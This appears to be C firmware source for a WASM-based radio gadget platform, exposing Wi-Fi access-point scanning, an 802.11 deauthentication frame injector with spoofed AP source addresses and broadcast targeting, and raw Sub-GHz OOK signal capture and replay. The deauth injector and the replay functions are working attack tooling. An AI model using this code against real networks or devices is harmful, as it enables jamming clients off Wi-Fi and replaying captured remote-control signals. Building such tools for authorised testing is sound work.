    int8_t   rssi;          /* +40 signal strength dBm */
    uint8_t  security;      /* +41 0=open 1=WEP 2=WPA 3=WPA2 4=WPA3 5=ENT */
    uint8_t  _pad[2];       /* +42 align last_seen_ms to 4-byte boundary */
    uint32_t last_seen_ms;  /* +44 k_uptime_get_32() when last seen */
};                          /* total 48 */
BUILD_ASSERT(sizeof(struct wifi_ap_wire) == WIFI_AP_ENTRY_SIZE,
             "wifi_ap_wire / akira_wifi_ap_t size mismatch");

static struct wifi_ap_wire              g_aps_buf[WIFI_APS_MAX];
static int                              g_aps_count;
static struct k_sem                     g_aps_sem;
static struct net_mgmt_event_callback   g_aps_cb;
static bool                             g_aps_cb_reg;

static uint8_t ap_map_security(enum wifi_security_type s)
{
    switch (s) {
    case WIFI_SECURITY_TYPE_NONE:            return 0;
    case WIFI_SECURITY_TYPE_WEP:             return 1;
    case WIFI_SECURITY_TYPE_WPA_PSK:         return 2;
    case WIFI_SECURITY_TYPE_PSK:
    case WIFI_SECURITY_TYPE_PSK_SHA256:
    case WIFI_SECURITY_TYPE_WPA_AUTO_PERSONAL:
    case WIFI_SECURITY_TYPE_FT_PSK:          return 3; /* WPA2 */
    case WIFI_SECURITY_TYPE_SAE:
    case WIFI_SECURITY_TYPE_SAE_H2E:
    case WIFI_SECURITY_TYPE_SAE_AUTO:
    case WIFI_SECURITY_TYPE_FT_SAE:
    case WIFI_SECURITY_TYPE_SAE_EXT_KEY:     return 4; /* WPA3 */
    default:                                 return 5; /* Enterprise / unknown */
    }
}

static void wifi_aps_event_handler(struct net_mgmt_event_callback *cb,
                                    uint64_t event, struct net_if *iface)
{
    ARG_UNUSED(iface);

    if (event == NET_EVENT_WIFI_SCAN_RESULT) {
        if (g_aps_count >= WIFI_APS_MAX) return;
        const struct wifi_scan_result *e =
            (const struct wifi_scan_result *)cb->info;
        if (!e) return;

        /* Deduplicate by BSSID; update RSSI if this reading is stronger */
        for (int i = 0; i < g_aps_count; i++) {
            if (memcmp(g_aps_buf[i].bssid, e->mac, 6) == 0) {
                if (e->rssi > g_aps_buf[i].rssi)
                    g_aps_buf[i].rssi = e->rssi;
                g_aps_buf[i].last_seen_ms = k_uptime_get_32();
                return;
            }
        }

        struct wifi_ap_wire *ap = &g_aps_buf[g_aps_count++];
        uint8_t slen = e->ssid_length < 32u ? e->ssid_length : 32u;
        memcpy(ap->ssid, e->ssid, slen);
        ap->ssid[slen]   = '\0';
        memcpy(ap->bssid, e->mac, 6);
        ap->channel      = e->channel;
        ap->rssi         = e->rssi;
        ap->security     = ap_map_security(e->security);
        ap->_pad[0]      = 0;
        ap->_pad[1]      = 0;
        ap->last_seen_ms = k_uptime_get_32();

    } else if (event == NET_EVENT_WIFI_SCAN_DONE) {
        k_sem_give(&g_aps_sem);
    }
}

/*
 * wifi_scan_aps(buf, buf_len) → int
 *
 * Runs a passive 802.11 scan and fills buf with akira_wifi_ap_t records.
 * Blocks up to WIFI_APS_TIMEOUT_MS ms. Returns the number of APs found,
 * or a negative errno on failure.
 *
 * Type string: "(*~)i" — WAMR validates ptr+len against WASM linear memory
 * and converts the WASM offset to a native pointer before the call.
 */
int akira_native_wifi_scan_aps(wasm_exec_env_t exec_env,
                                void *buf, uint32_t buf_len)
{
    AKIRA_CHECK_CAP_OR_RETURN(exec_env, AKIRA_CAP_RF_TRANSCEIVE, -EPERM);

    if (!buf || buf_len < WIFI_AP_ENTRY_SIZE) return -EINVAL;

    struct net_if *iface = net_if_get_wifi_sta();
    if (!iface) {
        LOG_ERR("wifi_scan_aps: no STA interface");
        return -ENODEV;
    }

    uint32_t max_aps = buf_len / WIFI_AP_ENTRY_SIZE;
    if (max_aps > WIFI_APS_MAX) max_aps = WIFI_APS_MAX;

    memset(g_aps_buf, 0, sizeof(g_aps_buf));
    g_aps_count = 0;
    k_sem_init(&g_aps_sem, 0, 1);

    if (!g_aps_cb_reg) {
        net_mgmt_init_event_callback(&g_aps_cb, wifi_aps_event_handler,
                                     NET_EVENT_WIFI_SCAN_RESULT |
                                     NET_EVENT_WIFI_SCAN_DONE);
        net_mgmt_add_event_callback(&g_aps_cb);
        g_aps_cb_reg = true;
    }

    LOG_INF("wifi_scan_aps: starting passive scan");
    int ret = net_mgmt(NET_REQUEST_WIFI_SCAN, iface, NULL, 0);
    if (ret) {
        LOG_ERR("wifi_scan_aps: scan request failed: %d", ret);
        return ret;
    }

    ret = k_sem_take(&g_aps_sem, K_MSEC(WIFI_APS_TIMEOUT_MS));
    if (ret) LOG_WRN("wifi_scan_aps: timeout, returning %d partial results",
                     g_aps_count);

    uint32_t n = (uint32_t)g_aps_count < max_aps
                 ? (uint32_t)g_aps_count : max_aps;
    memcpy(buf, g_aps_buf, n * WIFI_AP_ENTRY_SIZE);

    LOG_INF("wifi_scan_aps: done — %d APs", g_aps_count);
    return (int)n;
}

/* ── 802.11 deauthentication frame injector ─────────────────────────────── */

/*
 * 802.11 Management frame: Deauthentication (subtype 0xC).
 * 24-byte fixed layout per IEEE 802.11-2020 §9.3.3.1.
 */
struct __attribute__((packed)) deauth_frame {
    uint8_t  fc[2];      /* 0xC0 0x00 — Management, Deauthentication            */
    uint8_t  dur[2];     /* 0x3A 0x01 — NAV duration (~314 µs)                  */
    uint8_t  da[6];      /* Destination: target client or FF:FF:FF:FF:FF:FF      */
    uint8_t  sa[6];      /* Source: spoofed as AP BSSID                          */
    uint8_t  bssid[6];   /* BSS ID: AP BSSID                                     */
    uint8_t  seq[2];     /* Sequence control (incremented per frame)             */
    uint8_t  reason[2];  /* Reason code LE: 7 = Class-3 frame from non-assoc STA */
};

BUILD_ASSERT(sizeof(struct deauth_frame) == 24, "deauth_frame must be 24 bytes");

#define DEAUTH_MAX_COUNT      9999
#define DEAUTH_MIN_INTERVAL_MS  10
#define DEAUTH_MAX_INTERVAL_MS 1000

/*
 * wifi_deauth(bssid, client_mac, channel, count, interval_ms) → int
 *
 * Injects `count` 802.11 deauthentication frames directed at `client_mac`
 * (or broadcast FF:FF:FF:FF:FF:FF) from `bssid` on `channel`.
 * `interval_ms` is the inter-frame gap (min 10 ms).
 *
 * Returns the number of frames sent, or negative errno on error.
 * Requires AKIRA_CAP_WIFI_INJECT.
 *
 * Type string: "(**iii)i"
 */
int akira_native_wifi_deauth(wasm_exec_env_t exec_env,
                              void *bssid_ptr, void *client_ptr,
                              int32_t channel, int32_t count, int32_t interval_ms)
{
    AKIRA_CHECK_CAP_OR_RETURN(exec_env, AKIRA_CAP_WIFI_INJECT, -EPERM);

    if (!bssid_ptr || !client_ptr)          return -EINVAL;
    if (channel < 1 || channel > 14)        return -EINVAL;
    if (count   < 1 || count > DEAUTH_MAX_COUNT) return -EINVAL;
    if (interval_ms < DEAUTH_MIN_INTERVAL_MS) interval_ms = DEAUTH_MIN_INTERVAL_MS;
    if (interval_ms > DEAUTH_MAX_INTERVAL_MS) interval_ms = DEAUTH_MAX_INTERVAL_MS;

    /* "(**iii)i": WAMR validated only one byte of each pointer — re-check the
     * full 6-byte MAC before reading it. */
    wasm_module_inst_t inst = wasm_runtime_get_module_inst(exec_env);
    if (!inst ||
        !wasm_runtime_validate_native_addr(inst, bssid_ptr, 6) ||
        !wasm_runtime_validate_native_addr(inst, client_ptr, 6)) {
        return -EFAULT;
    }

    const uint8_t *bssid  = (const uint8_t *)bssid_ptr;
    const uint8_t *client = (const uint8_t *)client_ptr;

    /* Set the radio to the target channel before injection */
    esp_wifi_set_channel((uint8_t)channel, WIFI_SECOND_CHAN_NONE);

    struct deauth_frame frame;
    frame.fc[0]     = 0xC0; frame.fc[1]     = 0x00;
    frame.dur[0]    = 0x3A; frame.dur[1]    = 0x01;
    frame.reason[0] = 0x07; frame.reason[1] = 0x00; /* Reason 7 */
    memcpy(frame.da,    client, 6);
    memcpy(frame.sa,    bssid,  6);
    memcpy(frame.bssid, bssid,  6);

    int sent = 0;
    for (int32_t i = 0; i < count; i++) {
        /* Honour a stop between frames: this native holds no system lock, so
         * breaking out early is safe and keeps a misbehaving app bounded. */
        if (akira_runtime_stop_requested(exec_env)) {
            break;
        }

        /* Increment sequence number — low 12 bits of seq[0:1], LE */
        uint16_t seq = (uint16_t)(i << 4);
        frame.seq[0] = (uint8_t)(seq & 0xFF);
        frame.seq[1] = (uint8_t)(seq >> 8);

        esp_err_t err = esp_wifi_80211_tx(WIFI_IF_STA, &frame, sizeof(frame), true);
        if (err == ESP_OK) sent++;

        /* Stop-aware gap: a stop wakes this and the next loop test bails. */
        if (i < count - 1 && akira_runtime_sleep(exec_env, K_MSEC(interval_ms))) {
            break;
        }
    }

    LOG_INF("wifi_deauth: channel=%d count=%d sent=%d", channel, count, sent);
    return sent;
}

#endif /* CONFIG_WIFI && CONFIG_AKIRA_RF_FRAMEWORK */

/* ── Raw Sub-GHz OOK capture / replay ──────────────────────────────────── */

#define RF_RAW_MAX_BYTES 8192u

/* One call owns the chip (daemon paused, s_chip_lock held, driver busy-waiting)
 * for its whole duration, so a single call is capped at RF_RAW_MAX_CALL_MS:
 * longer captures/replays are made of several calls. */
int akira_native_rf_raw_capture(wasm_exec_env_t exec_env,
                                 uint32_t buf_wasm, uint32_t max_bytes,
                                 uint32_t sample_rate_hz, int32_t timeout_ms)
{
    AKIRA_CHECK_CAP_OR_RETURN(exec_env, AKIRA_CAP_RF_TRANSCEIVE, -EPERM);

    if (max_bytes == 0 || max_bytes > RF_RAW_MAX_BYTES) return -EINVAL;
    if (sample_rate_hz < RF_RAW_MIN_RATE_HZ || sample_rate_hz > RF_RAW_MAX_RATE_HZ) {
        return -EINVAL;
    }
    if (timeout_ms <= 0 || (uint32_t)timeout_ms > RF_RAW_MAX_CALL_MS) {
        timeout_ms = (int32_t)RF_RAW_MAX_CALL_MS;
    }

    uint8_t *buf = (uint8_t *)akira_wasm_ptr_to_native(exec_env, buf_wasm, max_bytes);
    if (!buf)
        return -EFAULT;

    int slot = rf_note_slot(exec_env);
    s_rf_raw_slot = slot;
    int ret = RF_CRITICAL(exec_env,
                          akira_rf_raw_capture(buf, max_bytes, sample_rate_hz,
                                               (uint32_t)timeout_ms));
    if (s_rf_raw_slot == slot) {
        s_rf_raw_slot = -1;
    }
    return ret;
}

int akira_native_rf_raw_replay(wasm_exec_env_t exec_env,
                                uint32_t buf_wasm, uint32_t len,
                                uint32_t sample_rate_hz, int32_t repeat)
{
    AKIRA_CHECK_CAP_OR_RETURN(exec_env, AKIRA_CAP_RF_TRANSCEIVE, -EPERM);

    if (len == 0 || len > RF_RAW_MAX_BYTES) return -EINVAL;
    if (sample_rate_hz < RF_RAW_MIN_RATE_HZ || sample_rate_hz > RF_RAW_MAX_RATE_HZ) {
        return -EINVAL;
    }
    if (repeat < 1) repeat = 1;

    /* Air time of one pass (8 samples/byte) plus the driver's per-repeat
     * overhead; the whole call (all repeats) must fit RF_RAW_MAX_CALL_MS so it
     * cannot own the chip indefinitely. */
    uint32_t pass_ms = (uint32_t)DIV_ROUND_UP((uint64_t)len * 8u * 1000u,
                                              sample_rate_hz) +
                       RF_RAW_REPEAT_OVERHEAD_MS;
    if (pass_ms > RF_RAW_MAX_CALL_MS) {
        return -E2BIG;
    }
    uint32_t max_repeat = RF_RAW_MAX_CALL_MS / pass_ms;
    if ((uint32_t)repeat > max_repeat) {
        repeat = (int32_t)max_repeat;
    }

    const uint8_t *buf = (const uint8_t *)akira_wasm_ptr_to_native(exec_env, buf_wasm, len);
    if (!buf)
        return -EFAULT;

    int slot = rf_note_slot(exec_env);
    s_rf_raw_slot = slot;
    int ret = RF_CRITICAL(exec_env,
                          akira_rf_raw_replay(buf, len, sample_rate_hz,
                                              (uint32_t)repeat));
    if (s_rf_raw_slot == slot) {
        s_rf_raw_slot = -1;
    }
    return ret;
}

/* Release RF resources of a WASM app when it ends, however it ends. After the
 * mesh (order 40), which hands any chip it owns back to the RF layer first. */
static void rf_release(int slot, const char *app_name)
{
    ARG_UNUSED(app_name);
    akira_rf_api_release(slot);
}

AKIRA_APP_RESOURCE_DEFINE(rf, 60, NULL, rf_release);

#else /* !CONFIG_AKIRA_WASM_RUNTIME */

void akira_rf_api_release(int slot)
{
    ARG_UNUSED(slot);
}

#endif /* CONFIG_AKIRA_WASM_RUNTIME */

/* ===== WASM exports =====
 * Registered with WAMR by the native API registry (akira_native_registry.h).
 * Import names and signatures are WASM ABI: see docs/api-stability-policy.md. */
#if defined(CONFIG_AKIRA_WASM_RUNTIME) && defined(CONFIG_AKIRA_WASM_API) && (defined(CONFIG_AKIRA_WASM_API) && defined(CONFIG_AKIRA_MODULE_RF) && defined(CONFIG_AKIRA_RADIO_MANAGER))
#include <akira_native_registry.h>

static const NativeSymbol akira_rf_natives[] = {
    {"rf_set_frequency",       (void *)akira_native_rf_set_frequency,       "(i)i",    NULL},
    {"rf_set_power",           (void *)akira_native_rf_set_power,           "(i)i",    NULL},
    {"rf_get_rssi",            (void *)akira_native_rf_get_rssi,            "()i",     NULL},
    {"rf_send",                (void *)akira_native_rf_send,                "(ii)i",   NULL},
    {"rf_select",              (void *)akira_native_rf_select,              "(i)i",    NULL},
    {"rf_recv_pop",            (void *)akira_native_rf_recv_pop,            "(iii)i",  NULL},
    {"rf_receive",             (void *)akira_native_rf_receive,             "(iii)i",  NULL},
    {"rf_set_modulation",      (void *)akira_native_rf_set_modulation,      "(i)i",    NULL},
    {"rf_set_spreading_factor",(void *)akira_native_rf_set_spreading_factor,"(i)i",    NULL},
    {"rf_set_bandwidth",       (void *)akira_native_rf_set_bandwidth,       "(i)i",    NULL},
    {"rf_set_coding_rate",     (void *)akira_native_rf_set_coding_rate,     "(i)i",    NULL},
    /* Raw OOK/ASK signal capture and replay (CC1101 / CC1121) */
    {"rf_raw_capture",         (void *)akira_native_rf_raw_capture,         "(iiii)i",  NULL},
    {"rf_raw_replay",          (void *)akira_native_rf_raw_replay,          "(iiii)i",  NULL},
};

AKIRA_NATIVE_API_DEFINE(akira_rf_api, "env", akira_rf_natives);
#endif

/* ===== WASM exports =====
 * Registered with WAMR by the native API registry (akira_native_registry.h).
 * Import names and signatures are WASM ABI: see docs/api-stability-policy.md. */
#if defined(CONFIG_AKIRA_WASM_RUNTIME) && defined(CONFIG_AKIRA_WASM_API) && (defined(CONFIG_AKIRA_WASM_API) && defined(CONFIG_WIFI) && defined(CONFIG_AKIRA_RF_FRAMEWORK))
#include <akira_native_registry.h>

static const NativeSymbol akira_rf_wifi_natives[] = {
    /* Passive 802.11 spectrum scan — per-channel max RSSI */
    {"wifi_scan_rssi", (void *)akira_native_wifi_scan_rssi, "(ii)i",      NULL},
    /* Passive 802.11 AP scan — full SSID/BSSID/channel/RSSI/security records */
    {"wifi_scan_aps",  (void *)akira_native_wifi_scan_aps,  "(*~)i",      NULL},
    /* 802.11 deauth frame injector — requires wifi.inject capability */
    {"wifi_deauth",    (void *)akira_native_wifi_deauth,    "(**iii)i",   NULL},
};

AKIRA_NATIVE_API_DEFINE(akira_rf_wifi_api, "env", akira_rf_wifi_natives);
#endif
